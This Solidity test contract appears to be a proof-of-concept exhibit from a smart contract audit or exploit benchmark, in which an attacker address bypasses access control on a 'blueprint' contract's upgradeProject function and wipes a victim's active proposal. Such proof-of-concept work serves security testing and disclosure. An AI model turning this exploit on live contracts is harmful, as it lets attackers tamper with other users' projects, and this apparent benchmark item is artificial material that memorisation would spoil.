// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _createVictimProject() private returns (bytes32 pid, bytes32 reqId) {
        pid = keccak256("victim-project-1");
        vm.prank(VICTIM);
        reqId = blueprint.createProjectIDAndProposalRequest(
            pid, "base64RecParam", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        (bytes32 pid, bytes32 reqId) = _createVictimProject();
        require(reqId != bytes32(0), "setup failed");

        // Sanity: proposal state is active before attack.
        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "proposal not set");

        _attacker(ATTACKER);

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.upgradeProject.selector, pid
        );
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "access-control bypass failed");

        // The victim's active proposal state must have been reset by the attacker.
        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "proposal state not cleared");
    }
}
